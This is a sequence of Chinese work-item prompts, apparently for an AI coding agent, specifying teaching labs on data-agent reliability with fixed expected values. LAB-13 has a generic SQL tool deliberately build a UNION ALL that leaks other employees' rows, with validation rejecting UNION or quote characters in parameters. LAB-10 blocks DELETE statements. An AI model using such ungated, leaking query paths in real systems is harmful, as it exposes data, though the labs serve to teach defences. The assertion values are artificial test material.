另外写上：计划使用的规则桩及其行为规则；规格卡里你认为有歧义或做不到的地方。本实验不演示「工具越多选错率越高」。

写完后停下，汇报「等待规划确认」。不要实现 LAB-13、LAB-09、LAB-10、DEMO-02 或更后面的实验。
```

---

## 提示词 WI-23 第二步：LAB-13 实现

FB-12 已于 2026-11-28 确认。实现以 `PLAN_FEEDBACK.md` 里「规划方确认」一节为准；该节与提案原文冲突时，以确认节为准。

```text
本轮执行 WI-23 第二步：实现 LAB-13。前置条件：demos/labs/PLAN_FEEDBACK.md 的 FB-12 状态为「规划方已确认（2026-11-28）」。

先读 LAB_PLAN.md 第 7.2 节 LAB-13 规格卡、第 12.4 节 LAB-13 那一行，以及 FB-12 的提案和「规划方确认」一节。不改第 12.4 节，不改 fixtures，不改 book/、demos/labs-r1/、demos/LAB_PLAN.md、demos/reviews/。不改 labs/lab01_task_recovery/run_lab01.py，不改 authz.py。

注册表：LAB-13，目录 lab13_tool_granularity_collaboration，章节 Ch11 (11.3–11.5)，required_capabilities 只有 sqlglot。原生层和降级层都运行整个实验，不要因为缺 native_duckdb 而整项 SKIP。

实验本体始终跑完下面五段。CLI 只加 --tool、--retry-layers、--retries-per-layer、--shared-credentials，并且只决定 interactive_cli_run。--tool 取 generic 或 parameterized，默认 parameterized。--retry-layers 默认 3。--retries-per-layer 是每层尝试次数上限，默认 4。--shared-credentials 用 BooleanOptionalAction，默认 False。

期望从运行结果计数，不要把确认过的数字写死成返回值。规则桩只决定 SQL 文本、命中哪份 SOP、失败是否发生、时钟和注入指令。

1. 工具粒度。GenericSqlToolPlannerStub 在两条触发输入下分别拼出跨表 UNION ALL，以及漏掉 sale_date 条件的 SQL。然后对 S1 快照真实执行。物理退款表是 sales_refunds。过滤用 warehouse_id = 'WH_EAST_01'、status = 'paid'、is_test_account = FALSE；日期用 sale_date >= ? AND sale_date < ?。UNION 那条查询结果为 3 行，其中 warehouse_id 属于 EMP-001 或 EMP-002 的行数是 2，合法汇总行的金额是 18000。漏日期过滤的查询金额是 45000，sqlglot 看到 has_date_partition_filter 为 False。参数化工具 query_warehouse_net_sales 只接受 warehouse_id、start_date、end_date。含 UNION 或引号的 warehouse_id 返回 INVALID_TOOL_PARAMETER，执行 0 次，泄露 0 行。缺日期返回 MISSING_REQUIRED_PARAMETER，执行 0 次。合法三元组 ("WH_EAST_01", "2026-07-01", "2026-10-01") 执行固化骨架，sqlglot 看不到 UNION，表引用只有 sales_orders 与 sales_refunds，has_date_partition_filter 为 True，结果 1 行、18000、泄露 0 行。这条路径不调用 LAB-04 的 AST 门禁。
2. 渐进披露。30 份 SOP 按 FB-12 的拼接规则生成。字符数用这些字符串的 len()。常驻 L1+L2 为 34290。只驻 L1 为 2880。意图含 procedure #07 或 sop-skill-07 时只加载 sop-skill-07 的 L2，合计 3927，loaded_l3_chars 为 0。不要用 warehouse metrics 当命中条件。不要断言 11.45%。不要把书稿 11.3.1 的示例抄进代码。
3. 重试乘数。三层各 3 次尝试的轨迹长度是 27，各 4 次是 64。轨迹记录每一层的第几次。顶层单独持有预算、内层尝试上限为 1 时，轨迹长度是 3 或 4。同一时刻在途次数是 1。测试数轨迹长度，不要只断言 n**3。
4. 长任务句柄，标 [SIMULATED]。注入时钟，不睡眠。同步等待 480 秒作业、调用方阈值 30 秒：状态 CALLER_TIMEOUT，原因码 SYNC_RPC_TIMEOUT，elapsed_s 为 30。异步在 0 秒返回 job_id job_lab13_async_0001、状态 RUNNING。轮询时刻 120、240、360 秒仍为 RUNNING，480 秒为 SUCCEEDED，poll_count 为 4。
5. 跨信任域委托。两个子进程只通过 stdin/stdout 交换一行 JSON，不开网络端口。只读进程没有可写凭证，直写被拒，原因码 CREDENTIAL_SCOPE_DENIED。可写进程完成委托。观察到的状态序列等于 submitted、working、input-required、completed。Artifact 的 content_sha256 在载荷未改时通过；载荷 UTF-8 改 1 个字节后失败，原因码 ARTIFACT_HASH_MISMATCH。同进程共享凭证时，只读入口直接写成功，in_process_write_count 为 1。方法名用提案里的 local_* 名字，README 写明不是 MCP 或 A2A 字段，进程隔离加凭证文件不等于 IAM 隔离。

反事实至少覆盖：参数化工具的泄露行数 0 对通用工具的 2；顶层预算轨迹 4 对嵌套轨迹 64；分进程拒绝直写对同进程直写成功。

子进程测试覆盖三个练习：--tool generic 得到泄露 2 行且漏过滤金额 45000；--tool parameterized 得到 18000 且 has_date_partition_filter 为 True；--retry-layers 3 --retries-per-layer 3 的嵌套轨迹为 27、顶层预算轨迹为 3；--shared-credentials 时 in_process_write_count 为 1。interactive_cli_run 的数字必须来自这次命令。

README 按 templates/LAB_README.md。首段写明：通用 SQL 路径故意不经过 LAB-04 门禁；字符数不是 Token；句柄和时钟是模拟；第 5 段不是 MCP 或 A2A 规范实现。能证明 / 不能证明两节都要有。不演示「工具越多选错率越高」。

不要实现 LAB-09、LAB-10、DEMO-02 或更后面的实验。做完即停。
```

---

## 提示词 WI-24：LAB-09 第一步（只提案）

第 12.4 节没有 LAB-09 的金额。环比数字必须从现有 `benchmarks["qoq_s1"]` 与种子重算，不能新造一笔分。

```text
本轮是 WI-24：LAB-09 的第一步，只设计不实现。前置条件：demos/reviews/P2_WI23_SIGNOFF.md 已存在（WI-23 已签收）。

先读 LAB_PLAN.md 第 7.2 节 LAB-09 规格卡、book/chapters/ch07.md 的 7.2.2、7.3、7.4.2、7.5，以及 benchmarks.py 里的 compute_qoq_breakdown。不改这些文件，不改 fixtures，不写实验代码，不新增目录，不跑实验，不调用 Google API。

在 demos/labs/PLAN_FEEDBACK.md 追加一条，标题为「FB-13 WI-24 LAB-09 关键断言值提案」。合成流事件写在这条反馈里，不要写入 fixtures。金额只允许使用现有 Q2/Q3 净额和 qoq_s1 的分产品差额。若手算与 benchmarks 不一致，写明冲突并停下，不要改表，也不要改 benchmarks。

每段都写出输入事件序列、期望状态或数字、手算过程。期望必须能从运行结果数出来。事件序列标为合成数据，不是真实 API 录制。不要把 3,000,000 字节真的分配出来；截断用你规定的行前缀模拟，并标明这是 3 MB 上限的本地近似。

1. 按位置配对。一条流里先出现作废候选 sql_a 和一次工具错误，再出现 sql_b、作业 J7 和成功结果。基线把第一条 SQL 绑到 J7。机制用规范化 AST：sql_b 与 J7 的 configuration.query.query 语义相同则关联为 VERIFIED、依据 JOB_QUERY_MATCH；sql_a 保持作废候选。再给两条只差空白或注释、AST 相同的 SQL，字节比较判为不同，AST 比较判为相同。漏掉退款连接的 SQL 与正确 SQL 的 AST 不同。
2. 截断求和。列出与 qoq_s1 对应的 5 行分组（季度、产品、净额分）。写明截断后可见的行前缀、可见行求和，以及按 pageToken 拉完后的行数和总额。拉齐后累计行数等于 totalRows，pageToken 为空。可见行求和必须小于完整总额。完整总额等于 Q2 净额加 Q3 净额这条现有口径，或你改用 qoq_s1 的 q3 净额并写清求和对象。不要另造金额。
3. 尾部错误。HTTP 响应头已经是 200，随后 Trailer 报错。基线看到最终文本就发布。机制把传输状态标为失败或未知，不发布。同一 (task_id, revision_no) 再发布一次，交付物条数仍为 1。观察节点只追加：关联边改为 SUPERSEDED 后，原始观察条数不减少，也不改写原节点。
4. 字符串与零基数。基线把金额当字符串比较，写出 "9000" 和 "18000" 的比较结果。机制用整数分和 Decimal：从 qoq_s1 取出总差额、各产品差额和环比字符串。产品 C 的基期为 0，增长率是 N/A_ZERO_BASE，不发生除零。各产品差额之和等于总差额。
5. 同一 SQL 两个作业。流里两段文本相同的 SQL 分别对应 J7 与 J8。关联状态为 AMBIGUOUS。派生结果采用最后一个 state 为 DONE 且 errorResult 为空的作业。写出你指定的那个作业的行集，以及为什么不是另一个。
6. 边界。Looker 或数据库连接器的流里没有 bigQueryJob。状态为 job_metadata_unobserved，jobs.get 调用次数为 0。核验等级低于持有作业句柄且回查成功的正式报送。权限错误 PERMISSION_DENIED 不进入下一次改写。

动手练习也写进同一条。实验本体将来始终跑完各段，这三个参数只决定交互运行：
- --truncate-at：截断行前缀的求和，对上你在第 2 段写的可见总额。
- --inject-trailer-error：不发布，传输状态不是成功。
- --attempts 3：同一条流里最多 3 段 generatedSql，第 3 段才绑定到成功作业；权限错误在第 1 段就停止。

另外写上：计划使用的本地作业回查桩（不是真实 BigQuery）；建议的 required_capabilities；规格卡里做不到的地方。本实验不调用 Google Cloud。

写完后停下，汇报「等待规划确认」。不要实现 LAB-09、LAB-10、DEMO-02 或更后面的实验。
```

---

## 提示词 WI-24 第二步：LAB-09 实现

FB-13 已于 2026-11-28 确认。实现以 `PLAN_FEEDBACK.md` 里「规划方确认」一节为准；该节与提案原文冲突时，以确认节为准。

```text
本轮执行 WI-24 第二步：实现 LAB-09。前置条件：demos/labs/PLAN_FEEDBACK.md 的 FB-13 状态为「规划方已确认（2026-11-28）」。

先读 LAB_PLAN.md 第 7.2 节 LAB-09 规格卡、book/chapters/ch07.md 的 7.2.2、7.3、7.4.2、7.5，以及 FB-13 的提案和「规划方确认」一节。不改第 12.4 节，不改 benchmarks.py，不改 fixtures/（含 stream_events.jsonl），不改 book/、demos/labs-r1/、demos/LAB_PLAN.md、demos/reviews/。不调用 Google API。

注册表：LAB-09，目录 lab09_streaming_evidence_completeness，章节 Ch07，required_capabilities 只有 sqlglot。原生层和降级层都运行整个实验，不要因为缺 native_duckdb 而整项 SKIP。

实验本体始终跑完下面六段。CLI 只加 --truncate-at、--inject-trailer-error、--attempts，并且只决定 interactive_cli_run。--truncate-at 默认 3。--inject-trailer-error 用 BooleanOptionalAction，默认 False。--attempts 默认 3。

金额从桩返回的行求和，再与 qoq_s1、q3_v2_net_s0_minor 对账。不要执行 sql_b。DATE '...' 不必在 SQLite 上跑通。不要把确认过的数字写死成函数返回值。规则桩只决定 SQL 文本、哪一页行、作业是否完结、尾部错误是否出现。六段合成流放在实验模块里，季度标签用 2026Q2 / 2026Q3。事件标 [SYNTHETIC_STREAM]。截断标 [SIMULATED]，用行前缀近似，不分配 3,000,000 字节。本地回查桩叫 LocalBigQueryJobStub，标 [STUB]，不是真实 BigQuery。

1. 按位置配对。流里先出现作废候选 sql_a 和 INVALID_ARGUMENT，再出现 sql_b、bq_job_J7 和结果。基线把 sql_a 绑到 J7。机制用 sqlglot 规范化 AST：sql_b 与 jobs_get("bq_job_J7") 的 configuration.query.query（sql_b 加注释和空白）一致，关联为 VERIFIED，依据 JOB_QUERY_MATCH；sql_a 保持 DISCARDED_CANDIDATE。只差空白或注释的两条 SQL，字节比较为 False，AST 比较为 True。漏掉 sales_refunds 连接的 SQL 与 sql_b 的 AST 比较为 False。
2. 截断求和。桩里的 5 行是 (2026Q2, A, 9000)、(2026Q2, B, 18000)、(2026Q3, A, 8000)、(2026Q3, B, 10000)、(2026Q3, C, 5000)。默认截断 rows[:3]，可见行求和 35000，pageToken 为 tok_page_2。第二页是 Q3 的 B 10000 与 C 5000，pageToken 为空，totalRows 为 5，jobComplete 为 True。拉齐后行数等于 totalRows，完整总额 50000，并且 35000 < 50000。分季合计 Q2 为 27000、Q3 为 23000，与 qoq_s1 一致。
3. 尾部错误。HTTP 200 且出现 FINAL_RESPONSE 之后，transport.trailerError 为 INTERNAL。基线直接发布。机制标 TRANSPORT_FAILED，published 为 False，deliverable_count 为 0。无尾部错误的流按 (task_id T_LAB09_PUB, revision_no 1) 发布两次，deliverable_count 仍为 1。该流写入 5 条观察节点；关联边改为 SUPERSEDED、link_versions 从 1 变为 2 之后，raw_observation_count 仍为 5，原节点 SHA-256 不变。
4. 字符串与零基数。基线判定 "9000" > "18000" 为 True，产品 C 基期为 0 时抛出 ZeroDivisionError。机制用整数分：9000 > 18000 为 False。从 qoq_s1 得到总差额 -4000、环比 -14.81%；A 为 -1000 / -11.11%，B 为 -8000 / -44.44%，C 为 5000 / N/A_ZERO_BASE，且 zero_division_raised 为 False。三项差额之和等于 -4000。
5. 同一 SQL 两个作业。sql 文本相同，先后对应 bq_job_J7 与 bq_job_J8，两者都是 DONE 且 errorResult 为空。关联状态为 AMBIGUOUS。按最后一个完结且无错误的作业采信 bq_job_J8：S1 的 5 行，Q2 27000、Q3 23000。J7 是更早的 S0：Q3 的 B 为 12000，Q3 合计 25000，等于 q3_v2_net_s0_minor。不要实现、也不要断言「J8 失败时回退 J7」。
6. 边界。没有 bigQueryJob 时状态为 job_metadata_unobserved，jobs_get_calls 为 0，核验标签为 STREAM_VISIBLE_ONLY，低于 JOB_VERIFIED_FORMAL。不要把 1 < 2 当成书里的等级分；若代码里保留本地次序，README 写明它不是书中的值。PERMISSION_DENIED 在第 1 段停止：rewrite_attempts_count 为 1，next_rewrite_triggered 为 False，状态 REJECTED_BY_AUTH。

反事实至少覆盖：位置配对绑 sql_a，对 AST 绑 sql_b；截断求和 35000 对拉齐 50000；尾部错误下基线发布对机制不发布；字符串比较为真对整数比较为假；采信 J8 的 Q3 23000 对 J7 的 Q3 25000。

子进程测试覆盖三个练习，数字必须来自这次命令：--truncate-at 3 得到 35000，且完整总额 50000；--truncate-at 1、2、4 分别得到 9000、27000、45000；--inject-trailer-error 时 published 为 False、deliverable_count 为 0，默认不注入时 published 为 True、deliverable_count 为 1；--attempts 3 时 sql_segments_observed 为 3、bound_on_attempt 为 3，权限路径的 auth_stop_attempt 为 1。

README 按 templates/LAB_README.md。首段写明：事件序列是合成数据，不是真实 API 录制；3 MB 上限用行前缀近似，没有分配 3,000,000 字节；LocalBigQueryJobStub 不是 BigQuery；核验标签是本地名字。能证明 / 不能证明两节都要有。

不要实现 LAB-10、DEMO-02 或更后面的实验。做完即停。
```

---

## 提示词 WI-25：LAB-10 实现

第 12.4 节已经锁定 LAB-10 的两行关键值，本工作项跳过提案，直接实现。金额对上现有基准键，不新增一笔分。

```text
本轮执行 WI-25：实现 LAB-10。前置条件：demos/reviews/P2_WI24_SIGNOFF.md 已存在（WI-24 已签收）。

先读 LAB_PLAN.md 第 7.2 节 LAB-10 规格卡、第 12.4 节 LAB-10 那两行，book/chapters/ch09.md 的 9.1.1（表 9-1）、9.1.2、9.2、9.3.3、9.6，以及 book/chapters/ch14.md 的表 14-1。不改第 12.4 节，不改 benchmarks.py，不改 fixtures/，不改 book/、demos/labs-r1/、demos/LAB_PLAN.md、demos/reviews/。不调用 Google API，不安装、不调用 Wren。

注册表：LAB-10，目录 lab10_technical_success_semantic_gate，章节 Ch09，required_capabilities 为 ("sqlglot", "native_duckdb")。降级层整项 SKIP。绑定校验必须来自 DuckDB 的 EXPLAIN 报错，不要用 sqlglot 的列名表假装绑定失败。D-1 写明兼容层做不了这层区分。

实验本体始终跑完下面五段。CLI 只加 --definition 与 --disable-gate，并且只决定 interactive_cli_run。--definition 取 v1、v2、wrong，默认 v2。--disable-gate 默认空；取 L5 时关掉第 9.2 节的数值对账。

金额来自对种子数据执行 SQL 的结果，再与基准键对照。契约口径 v2 的已批准 Q3 净额是 q3_v2_net_s1_minor。漏扣退款在 S1 上的执行结果必须等于 q3_v1_discounted_minor。同一条 v2 SQL 在 S0 上等于 q3_v2_net_s0_minor，在 S1 上等于 q3_v2_net_s1_minor。过滤沿用现有口径：status = 'paid'、is_test_account = FALSE、sale_date 左闭右开 2026-07-01 到 2026-10-01，退款只计 refund_status = 'settled'。S0 与 S1 的退款集合与 benchmarks 使用同一规则。若执行结果与这些键不一致，写入 PLAN_FEEDBACK.md 并停下，不要改第 12.4 节，也不要改基准。

六道技术关口按表 9-1，不要和第 9.2 节的 L1–L6 编成同一套序号。L1–L6 用规格卡上的名字：契约范围、关系代数与精度、条件化完整性、就绪水位、守恒、表述忠实度。第 12.4 节的「第六关」是独立基准对账；--disable-gate L5 关掉的就是拦住 25000 的这一层。书稿 9.6 还写了 L1/L2 能发现缺退款连接。本实验以第 12.4 节为准：漏扣退款的 SQL 只引用 sales_orders、列都存在，前五关保持通过并真正执行；不要在前五关用「必须出现退款连接」提前拒绝它。README 写明这是相对 9.6 的收窄。

1. 六道关口。错误定义（S1，漏扣退款）通过编译、策略、dry-plan、EXPLAIN、执行，执行金额等于 q3_v1_discounted_minor；第六关对照 q3_v2_net_s1_minor 失败，不发布，状态 FAILED_SEMANTICS。同一快照上的 v2 SQL 第六关通过，金额等于 q3_v2_net_s1_minor。SELECT invented_column FROM sales_orders：sqlglot 解析与 dry-plan 通过，DuckDB EXPLAIN 失败，不取结果金额。DELETE 在策略关被拒绝，原因码 BLOCKED_STATEMENT，不进入 EXPLAIN。
2. 三种成因。三个自变量是 definition_version、snapshot_id、implementation_ast。三者都可能得到与 q3_v1_discounted_minor 相同的金额，分类不得只看这个数。CASE-DEFECT-01：契约 v2、快照 S1、AST 漏扣退款，FAILED_SEMANTICS。CASE-DEFINITION-01：契约 v1、快照 S1、AST 与 v1 一致，金额等于 q3_v1_discounted_minor，不是缺陷；相对 v2 的原因码用仓库里已有的 METRIC_DEFINITION_UPGRADE。CASE-SNAPSHOT-01：契约 v2、AST 与 v2 一致，S0 金额等于 q3_v2_net_s0_minor，放行 PRELIMINARY；同一 SQL 在 S1 等于 q3_v2_net_s1_minor，放行 FORMAL；原因码用仓库里已有的 LATE_REFUND_INGESTION。不要把缺陷改判成口径演进，也不要把 S0 初版判成 SQL 写错。
3. 记忆晋升。基线把执行成功（DONE）的错误定义 SQL 写入示例库，下一次检索复用它，金额仍等于 q3_v1_discounted_minor。机制只在第六关通过后写入；错误定义被拦时示例库条数为 0，随后命中已批准 v2 模板，金额等于 q3_v2_net_s1_minor。
4. L6 边界。用固定词表做启发式检查，不是模型。含「仓库缺货」或「市场需求萎缩」的正式结论被剥离，相关句子进入 FOLLOWUP_QUESTIONS，留下的文本只保留算术贡献。不含这些词的改写（如「买家兴趣变淡」）漏检。把「报告中没有缺货字段」误伤一次。README 写明会漏检，也会误伤。
5. 条件化完整性只做本地规则：结果行数等于本次查询返回的行数，且没有把截断标记当成全量。不调用 jobs.get，不分配 3,000,000 字节。

反事实至少覆盖：错误定义执行金额对上 q3_v1_discounted_minor、第六关不发布，对 v2 发布且金额对上 q3_v2_net_s1_minor；invented_column 解析通过对 EXPLAIN 失败；同一金额的三类成因标签互不相同；基线示例库复用错误 SQL，对机制示例库条数 0。

子进程测试覆盖四次 interactive_cli_run，数字必须来自该次命令：--definition v2 发布且金额等于 q3_v2_net_s1_minor；--definition v1 金额等于 q3_v1_discounted_minor，分类不是 CASE-DEFECT-01；--definition wrong 不发布，拦截层是第六关；--definition wrong --disable-gate L5 发布，金额等于 q3_v1_discounted_minor。

README 按 templates/LAB_README.md。首段写明：本实验用 sqlglot 与 DuckDB EXPLAIN 复现表 9-1 的机制，不是 Wren，也不是 DA-006 的原实验；证据等级是 [D1]。能证明 / 不能证明两节都要有。不能证明真实 BigQuery dry-run 或 Wren 的行为。

不要实现 DEMO-02 或更后面的实验。做完即停。
```

---

## 提示词 WI-30：LAB-07 第一步（只提案）

规划方已于 2026-11-28 把本步写进 `demos/labs/PLAN_FEEDBACK.md` 的 FB-14，并在同一节确认。不要再跑下面这段去重写提案。实现要等第二步提示词。

第 12.4 节没有 LAB-07 的关键值。字段名和 50 列里的 3/47 已经在规格卡和第 3.3 节里，提案只能把它们写成可数的前后状态，不能另造金额。

```text
本轮是 WI-30：LAB-07 的第一步，只设计不实现。前置条件：demos/reviews/P2_SIGNOFF.md 已存在（P2 已签收）。

先读 LAB_PLAN.md 第 7.2 节 LAB-07 规格卡，以及 book/chapters/ch03.md 的 3.3.2、3.3.3、3.8。不改这些文件，不改 fixtures，不改 benchmarks.py，不改 catalog_context.py，不写实验代码，不新增目录，不跑实验，不调用 Google API。

在 demos/labs/PLAN_FEEDBACK.md 追加一条，标题为「FB-14 WI-30 LAB-07 关键断言值提案」。目录状态写在这条反馈里。内存目录是本地模拟，标 [SIMULATED]，不是 Knowledge Catalog。

下面这些字符串直接沿用书里的例子，不要改名：
- 条目 projects/demo/locations/us-central1/entryGroups/custom/entries/orders
- Aspect 键 demo.us-central1.usage-contract
- 初始 data：grain = one_row_per_sales_line，domain_scope = finance_reporting，rule_ref = rules/net-sales/v2，evidence_ref = checks/order-grain/run-17
- 只更新证据时，请求体里的 data 只有 evidence_ref = checks/order-grain/run-18

每段写出请求参数、写前字段、写后字段和条数。期望必须能从运行结果数出来。不要新增一笔分，也不要改种子表来凑 50 个物理列。50 个分类标签是目录里的合成列路径。

1. 部分字段替换。基线只提交 evidence_ref。写回后该 Aspect 只剩这一个字段，grain、domain_scope、rule_ref 都不在。机制先读全量再合并：四个字段都在，evidence_ref 变为 run-18，另外三个与初始值相同。同一 Entry 上的其他 Aspect 条数不变。
2. 范围删除。列出 50 个列路径键，以及扫描实际返回的前 3 个。基线在覆盖回执不完整时仍把 deleteMissingAspects 设为 true，分类标签剩 3 条，被删 47 条。机制看到覆盖不完整就强制 deleteMissingAspects 为 false，50 条都还在，其中那 3 条被更新。再写一组写集：调用方所有权只覆盖 data-classification 的列路径，请求却展开到 usage-contract。机制拒绝，原因码你来命名并固定下来，删除条数为 0。写出 W_request 与 W_owner 的具体键，并说明 W_request 不是 W_owner 的子集。
3. 幽灵条目。allowMissing 为 true，路径相对 orders 只错一个字符。写出这个错误路径。基线不返回 NOT_FOUND，条目总数变为 2，原条目的四个字段不变。机制锁定 allowMissing 为 false，返回 NOT_FOUND，条目总数仍为 1。
4. 并发读改写。两个写入者读到同一份初始 data。A 只想把 evidence_ref 改成 run-18，B 只想把 domain_scope 改成另一个你写明的值。基线按到达顺序整份替换，后写者的 data 覆盖先写者，先写者改过的字段丢失。机制对同一 (entry, aspect_type, path) 走单写者队列，队列里按增量合并而不是重放过期的整份 data，两个改动都留下。写明到达顺序，以及基线和机制各自的最终四个字段。目录没有 etag，也不要给 Entry 发明 ifMatch。
5. 边界。概念条目、表条目、查询模板是三份独立对象。只 PATCH 表条目成功后，另外两份的内容哈希不变，配套一致为假。不要改 LAB-03，不要改 fixtures/release_manifest.json。单对象写成功不能推出这三份已经一起发布。

动手练习也写进同一条。实验本体将来始终跑完各段，这三个参数只决定交互运行：
- --scan-coverage 3/50：可见列 3，若按基线删除则剩余分类标签 3；机制在不完整覆盖下仍保留 50。
- --allow-missing：为真时造出你写的那条幽灵路径且条目数为 2；为假时 NOT_FOUND 且条目数为 1。
- --concurrent-writers 2：按你写的到达顺序，给出基线最终缺哪个字段、机制最终四个字段是否都在。

另外写上建议的 required_capabilities。这个实验不查库，建议空元组，原生层和降级层都跑整个实验。不调用 Knowledge Catalog。

写完后停下，汇报「等待规划确认」。不要实现 LAB-07、LAB-08 或更后面的实验。
```

---

## 提示词 WI-30 第二步：LAB-07 实现

FB-14 已于 2026-11-28 确认。实现以 `PLAN_FEEDBACK.md` 里 FB-14 的正文和「规划方确认」为准。

```text
本轮执行 WI-30 第二步：实现 LAB-07。前置条件：demos/labs/PLAN_FEEDBACK.md 的 FB-14 状态为「规划方已确认（2026-11-28）」。

先读 LAB_PLAN.md 第 7.2 节 LAB-07 规格卡、book/chapters/ch03.md 的 3.3.2、3.3.3、3.8，以及 FB-14 全文。不改第 12.4 节，不改 benchmarks.py，不改 fixtures/（含 catalog_context_releases.json 与 release_manifest.json），不改 catalog_context.py，不改 labs/lab03_metrics_verified_queries/，不改 book/、demos/labs-r1/、demos/LAB_PLAN.md、demos/reviews/。不调用 Google API。

注册表：LAB-07，目录 lab07_catalog_metadata_write，章节 Ch03，required_capabilities 为空元组。原生层和降级层都运行整个实验，不要整项 SKIP。目录状态放在实验模块的内存对象里，标 [SIMULATED]，不是 Knowledge Catalog。不要从 fixtures 装入这份目录。

实验本体始终跑完下面五段。CLI 只加 --scan-coverage、--allow-missing、--concurrent-writers，并且只决定 interactive_cli_run。--scan-coverage 默认 3/50。--allow-missing 用 BooleanOptionalAction，默认 False。--concurrent-writers 默认 2。

条数和字段从目录的写后状态数出来，不要把确认过的数字写死成返回值。不要给 Entry 增加 etag 或 ifMatch。

1. 部分字段替换。表条目是 projects/demo/locations/us-central1/entryGroups/custom/entries/orders。契约 Aspect 键是 demo.us-central1.usage-contract。初始 data 四个键：grain = one_row_per_sales_line，domain_scope = finance_reporting，rule_ref = rules/net-sales/v2，evidence_ref = checks/order-grain/run-17。请求 updateMask=aspects，aspectKeys 只有这个契约键，deleteMissingAspects=false，请求体 data 只有 evidence_ref = checks/order-grain/run-18。基线整份替换后，该 Aspect 只剩 evidence_ref。机制先读全量再合并，四个键都在，前三个保持初始值。同一条目上的 demo.us-central1.unit-spec（路径 @Schema.discounted_minor，unit = CNY_MINOR_CENTS）写前写后都是 1 条。
2. 范围删除。分类 Aspect 键 demo.us-central1.data-classification，路径 @Schema.col_01 到 @Schema.col_50，初始 classification = internal。扫描回执 coverage = 3/50，full_coverage_confirmed = false，只返回前 3 个路径，并把它们改成 restricted。基线仍用 deleteMissingAspects=true 覆盖全部列路径，剩余 3 条且都是 restricted，删除 47 条。机制在覆盖不完整时把 deleteMissingAspects 降为 false，剩余 50 条，前 3 条是 restricted，其余 47 条仍是 internal。所有权场景单独起一份同时有这 50 条分类和四个初始契约字段的目录：W_owner 只有那 50 个分类键，W_request 再加根路径的 usage-contract。机制拒绝，原因码 WRITE_SET_OUTSIDE_OWNERSHIP，删除条数 0，50 条分类仍是 internal，契约四个字段保持初始值。
3. 幽灵条目。错误路径是 projects/demo/locations/us-central1/entryGroups/custom/entries/orderz。基线 allowMissing=true，不返回 NOT_FOUND，条目总数 2，原条目四个字段不变。机制 allowMissing=false，返回 NOT_FOUND，条目总数 1，没有 orderz。
4. 并发读改写。A、B 读到同一份初始 data，到达顺序是 A 然后 B。A 的增量只改 evidence_ref 为 run-18。B 的增量只改 domain_scope 为 finance_close。基线按整份替换，后写者覆盖：domain_scope 为 finance_close，evidence_ref 仍是 run-17，grain 与 rule_ref 仍是初始值。机制对同一个 (entry, aspect_type, path) 走单写者队列，按增量合并，不重放过期整份。最终四个键都在：domain_scope 为 finance_close，evidence_ref 为 run-18，grain 与 rule_ref 仍是初始值。
5. 边界。三份对象都在这份内存目录里：概念条目 projects/demo/locations/us-central1/entryGroups/finance-cs/entries/documents/concepts/net_sales_v2，表条目就是 orders，查询模板 projects/demo/locations/us-central1/entryGroups/finance-cs/entries/queryTemplates/vq_net_sales_qoq。只 PATCH 表条目成功后，概念条目和查询模板的内容哈希与写前相同，changed_object_count 为 1，companion_consistent 为 false。哈希用两次读取算出来。

反事实至少覆盖：契约 Aspect 只剩 1 个键对合并后 4 个键；分类标签 3 条对 50 条；幽灵条目总数 2 对 NOT_FOUND 时的 1；基线 evidence_ref 仍是 run-17 对机制的 run-18。

子进程测试覆盖三次 interactive_cli_run，数字必须来自该次命令：--scan-coverage 3/50 时基线剩余 3、机制剩余 50；--allow-missing 时条目数为 2 且存在 orderz，默认不打开时原因码 NOT_FOUND 且条目数为 1；--concurrent-writers 2 时基线 evidence_ref 仍是 run-17，机制 evidence_ref 是 run-18 且 domain_scope 是 finance_close。

README 按 templates/LAB_README.md。首段写明：内存目录是本地模拟，不是 Knowledge Catalog；Entry 没有 etag；单对象写成功不代表概念条目、表条目和查询模板已经一起发布。能证明 / 不能证明两节都要有。

不要实现 LAB-08 或更后面的实验。做完即停。
```

---

## 提示词 WI-31 第二步：LAB-08 实现

FB-15 已于 2026-11-28 确认。实现以 `PLAN_FEEDBACK.md` 里 FB-15 的正文和「规划方确认」为准。

```text
本轮执行 WI-31 第二步：实现 LAB-08。前置条件：demos/labs/PLAN_FEEDBACK.md 的 FB-15 已于 2026-11-28 确认。

先读 LAB_PLAN.md 第 7.2 节 LAB-08 规格卡、book/chapters/ch01.md 第 1.5 节、book/chapters/ch02.md 第 2.1.3 节、book/chapters/ch06.md 第 6.1.2、6.2、6.3 图 6-1、6.5、6.6，以及 FB-15 全文。不改第 12.4 节，不改 benchmarks.py，不改 fixtures/，不改 contracts.py，不改 book/、demos/labs-r1/、demos/LAB_PLAN.md、demos/reviews/。不调用 Google API，不调用大模型。

注册表：LAB-08，目录 lab08_task_contract_clarification_routing，章节 Ch01、Ch02、Ch06，required_capabilities = ("sqlglot",)。原生层和降级层都运行整个实验，不要整项 SKIP。口径目录、契约和干跑字节放在实验模块里。干跑字节标 [SIMULATED]，不是 BigQuery dry run。契约对象不要改共用的 TaskContract。JSON Patch 只在实验模块里实现 add 和 replace，不新增依赖。

金额从 compute_period_metrics 算出来，再对照基准键。订单行是 sales_orders 拼上 test_account_orders，退款用 refund_events_s1，半开区间 2026-07-01 至 2026-10-01。不要把确认过的金额写死成返回值。

实验本体始终跑完下面七段。CLI 只加 --question、--org-default、--history-window，并且只决定 interactive_cli_run。--question 默认「2026Q3 销售额」。--org-default 默认空。--history-window 默认 2。

目录按注册顺序只有三条，歧义词都是「销售额」。gross_sales 的专用同义词是含税、毛额，金额键 q3_gross_minor。discounted_v1 的专用同义词是折后，金额键 q3_v1_discounted_minor。net_sales_v2 的专用同义词是净销售、扣退，金额键 q3_v2_net_s1_minor。基线只看专用同义词，按注册顺序取第一条命中。

1. 三次措辞。「2026Q3 含税销售额」命中 gross_sales，金额等于 q3_gross_minor。「2026Q3 折后销售额」命中 discounted_v1，金额等于 q3_v1_discounted_minor。「2026Q3 扣退净销售额」命中 net_sales_v2，金额等于 q3_v2_net_s1_minor。
2. 聊天窗口。四条历史写在实验模块里：user「统计 2026 年 Q3 净销售额，剔除测试账号」；assistant「已按 net_sales_v2 且 is_test_account = FALSE 记录」；user「时间窗用半开区间 2026-07-01 到 2026-10-01」；assistant「时间窗已记下」。窗口取末尾 N 条。基线只从可见文本里找「剔除测试账号」或「is_test_account = FALSE」。窗口 4 时基线金额等于 q3_v2_net_s1_minor。窗口 2 时基线金额等于 q3_v2_net_s1_minor 加上 L8_TEST 的 15000，这个和是 38000。机制在第 1 条就把 is_test_account = FALSE 写入契约，窗口改成 2 以后金额仍等于 q3_v2_net_s1_minor。
